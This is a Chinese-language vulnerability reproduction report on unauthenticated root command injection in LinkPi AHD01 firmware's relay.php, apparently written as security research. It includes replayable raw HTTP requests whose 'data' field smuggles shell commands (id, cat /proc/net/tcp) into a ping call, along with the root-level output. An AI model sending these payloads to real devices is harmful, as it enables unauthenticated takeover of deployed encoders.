# VULN-relay-ctx-cmdinj-multi —— LinkPi AHD01 20260930 `relay.php` 多方法未认证命令注入（每个方法独立 sink：`systemNetTest` 等）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi AHD01（HiSilicon HI3516CV610，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`）
- 组件：`/link/webflex/link/relay.php` + `link/ctx/system.php`、`link/ctx/conf.php` 等（与 ENC1 字节一致）
- 根因：
  - `relay.php` 未鉴权即派发 `Link\Api\<class>::<func>`。
  - 同一下派发器下多个方法各自把请求字段拼进 `exec()`：代表 sink `System::systemNetTest` → `exec('ping '.$param.' -c1 -W 1', $output)`（system.php:86/88）；另有 `Conf::updateTimezoneConf`（`exec("cp .../zoneinfo/".$area."/".$city." /etc/localtime")`）、`Conf::setFlipValue`（`exec("fw_setenv flip ".$flip)`）、`System::formatDisk`、`System::tailscale` 等。
- 触发：未认证 `POST /link/relay.php` `class=system` `func=systemNetTest`，`data=127.0.0.1 -c1 -W 1; id > /link/config/net_<x>.txt; ...`。
- 可观察现象（实测）：
  - `systemNetTest` 返回含 ping 输出的 `data` 数组；`GET /config/net_89171eda.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`（86 帧，sha256 `e52e6ac82d762997e32661d577c46586f9efd846bb658190636f095d02215eca`）、`poc/VULN-relay-ctx-cmdinj-multi.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 口径：与 `VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-saveconfigfile-filewrite-rce` 相同——同一个未认证入口（relay.php，CVE-2026-155911 入口）下，每个方法各自是一个独立 sink（不同函数、不同 exec 调用点、不同入参字段）。按协调者要求合并为 1 条条目；除特别注明外均在容器内实测（`POST /link/relay.php` 注入 `id > /link/config/<probe>` → `GET /config/<probe>` 200 `uid=0(root)`）。
- 完整同类方法表见同源 ENC1 报告 §2（注意 ENC1 的表格列出大量 `Conf`/`System` 方法；AHD01 的 webflex 与该报告所用的 199 版本在方法面上与 ENC1 字节一致，本轮只重测了代表 sink）。
- 需要的运行状态：仅 nginx + php-fpm（镜像已起），无需 daemon/重启。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-ahd01-20260930.zip`（61,583,255 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3516CV610/rootfs/rootfs-ahd01-20260930.zip`，
  Last-Modified 2026-10-10）
  - zip sha256：`602eea01f447809aaac3754586a649d55fa76ab49c89692c6bbbe403190a3dba`
  - `rootfs.ubifs`（UBI 镜像，73,793,536 字节，卷号 164009923）sha256：`5339b12183e64d10ad4cc71167dba1cc052ebdcded13b463507503731c53e559`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.ubifs`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=286, files=1717, exec=794, links=1557；
    ubireader 在非 root 下提取为 0644）；`var/run/crond.reboot` 原 inode 000，chmod 644 供 docker build 读取。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI 20260930 逐字节一致（与 ENC1 比对仅 ENC1 多 `mixer/`）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/link/shell` 与 MINI 20260930 一致，仅 `app.sh` 的默认（非 developer）分支少 `/link/bin/onvif/wsdd` 与 `/link/bin/onvif/onvif_srvd` 两行（`start_monitor()` 因之不启动 onvif）；
    与 ENC1V3 相比另差 `init/chip.sh`（HI3516CV610 初始化）与 `uvc.sh`。`/usr/nginx/conf` 与 ENC1V3 逐字节一致。
- **镜像**：`linkpi-ahd01:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ad5746d37068b844946ea8282b72dee01534b1239ae94a2161583ac9e86d264d`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（musl，`/lib/ld-musl-arm.so.1`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（静态链接，不需要 LD_LIBRARY_PATH）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（stat XML 内 `<nginx_http_flv_version>1.2.4</...>`），
    `X-Powered-By: PHP/7.3.29`（比 ENC1V3 的 PHP 8.0.28 更旧），php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 / ENC1V3 的差异**（迁移对照用）：
  1. 芯片 HI3516CV610（ENC1 为 HI3520DV400，ENC1V3 为 SS524V100）；rootfs 为 UBIFS；
     AHD01 是 AHD 输入机型（`hardware.json` `interfaceV[0].name=AHD`、`board.json` 解码 `ARK7128`），
     MINI 是 HDMI 输入（`IT6801`）；rootfs 与 MINI 20260930 除 11 个配置文件（board/hardware/config/group/fac
     与 `app.sh`）外逐字节一致。
  2. `/link/webflex`（全部 PHP）与 ENC1 / ENC1V3 / MINI 字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.34.1**（ENC1 1.20.2；ENC1V3 1.31.1）——`tar` 拒绝符号链接成员；
  4. **PHP 7.3.29**（ENC1 / ENC1V3 为 8.0.28）且构建**缺 `uniqid()`**——`lph_login` 端点 fatal（500）；
  5. **没有 `/link/bin/Monitor`**（app.sh 的 `mk_mon_monitor` 在 HI3516CV610 上也返回空）→ `/RPC6`(7020) 无后端，
     Monitor 入口在本机不可达；
  6. `/etc/group` 里 gid 0 同时被命名为 `audio`（`audio:x:0:audio` 排在 root 之后），BusyBox `id` 显示
     `gid=0(audio) groups=0(audio)`（不是 gid 变了，是名字查找取到了 audio）；
  7. `service.json`：ndi/sls/frp/trans=false（ENC1V3 的 ndi/sls/frp 为 true）；无 PTZ/IT6630/Scriptor/mqtt/sls/gdb；
     新增 `uvc.sh`、`misc/capture.json`、`trans.json`。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_ahd01_20260930 linkpi-ahd01:20260930
PORT=$(docker port linkpi_ahd01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-ctx-cmdinj-multi.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-ctx-cmdinj-multi \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/net_89171eda.txt` | 404 | 153 |
| 38 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/net_89171eda.txt` | 200 | 41 |
| 63 | `GET /config/net_src_4301e1e1.txt` | 200 | 2550 |
| 79 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e793650b597c37f90383b800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e1ceda25955f3a749ec8bc5f0575593a; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/net_<hex>.txt` → 404

```http
GET /config/net_89171eda.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e793650b597c37f90383b800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/systemNetTest`，`data` 拼 `; id > …; cat /proc/net/tcp > …; #`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 155
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e793650b597c37f90383b800
Connection: close

{"url": "system/systemNetTest", "data": "127.0.0.1 -c1 -W 1; id > /link/config/net_89171eda.txt; cat /proc/net/tcp > /link/config/net_src_4301e1e1.txt; #"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=fb7edb2e56359c278b980d17f66eddef; path=/

{
    "data": [
        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",
        "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.346 ms",
        "",
        "--- 127.0.0.1 ping statistics ---",
        "1 packets transmitted, 1 packets received, 0% packet loss",
        "round-trip min\/avg\/max = 0.346\/0.346\/0.346 ms"
  …
```

### 第 4 步：读回：`GET /config/net_<hex>.txt` → `uid=0(root)`

```http
GET /config/net_89171eda.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e793650b597c37f90383b800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(audio) groups=0(audio)
```

### 第 5 步：来源：`GET /config/net_src_<hex>.txt`

```http
GET /config/net_src_4301e1e1.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e793650b597c37f90383b800
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   8: 050011AC:0050 0141A8C0:BFAF 01 00000000:00000000 00:00000000 00000000     0        0 452745976 2 0000000014371777 20 4 31 10 -1
  10: 050011AC:0050 0141A8C0:40F4 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-ctx-cmdinj-multi.pcap`：**86 帧**；sha256 `e52e6ac82d762997e32661d577c46586f9efd846bb658190636f095d02215eca`
- nonce：`RV-e793650b597c37f90383b800`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57146`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/net_89171eda.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php system/systemNetTest (data='127.0.0.1 -c1 -W 1; id > /link/config/net_89171eda.txt; cat /proc/net/'): HTTP 200 body[:100]='{\n    "data": [\n        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",\n        "64 bytes from 127.0.0.'` |
| PASS | `verify: GET /config/net_89171eda.txt -> uid=0(root) (exec('ping '.$param.' -c1 -W 1')): HTTP 200 body='uid=0(root) gid=0(audio) groups=0(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 49071), ('172.17.0.5', 80, '192.168.65.1', 16628)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 表内每个同类方法未在 AHD01 上逐条重跑（ENS 代码一致，复用 ENC1 的逐条实测记录）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
